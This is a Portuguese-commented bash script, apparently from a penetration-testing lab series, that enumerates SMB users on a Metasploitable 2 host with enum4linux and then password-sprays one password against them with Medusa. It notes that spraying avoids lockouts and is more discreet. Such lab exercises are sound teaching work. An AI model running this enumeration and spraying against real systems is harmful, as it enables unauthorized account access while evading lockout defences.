#!/usr/bin/env bash
# =============================================================
# Cenário 3 — Password spraying em SMB + enumeração de usuários
# Alvo: Metasploitable 2 (Samba 3.x) nas portas 139/445
# =============================================================
# "Password spraying" = testar UMA senha contra MUITOS usuários,
# o oposto da força bruta clássica. Evita travar contas por excesso
# de tentativas e é mais discreto.
#
# Uso: ./02_smb_spray.sh

ALVO="192.168.128.2"
USUARIOS="../wordlists/usuarios.txt"
SENHA_UNICA="msfadmin"

echo "[*] Etapa 1 — Enumerando usuários via SMB em $ALVO (enum4linux)"
echo "-------------------------------------------------------------"
# -U  lista os usuários do servidor Samba
enum4linux -U "$ALVO"

echo
echo "[*] Etapa 2 — Password spraying: senha '$SENHA_UNICA' contra todos os usuários"
echo "-------------------------------------------------------------"
# -p  (minúsculo) usa UMA senha para todos os usuários da lista
# -M smbnt  módulo SMB do Medusa
medusa -h "$ALVO" -U "$USUARIOS" -p "$SENHA_UNICA" -M smbnt -t 2

echo
echo "[*] Fim. Procure pelas linhas marcadas com [SUCCESS]."
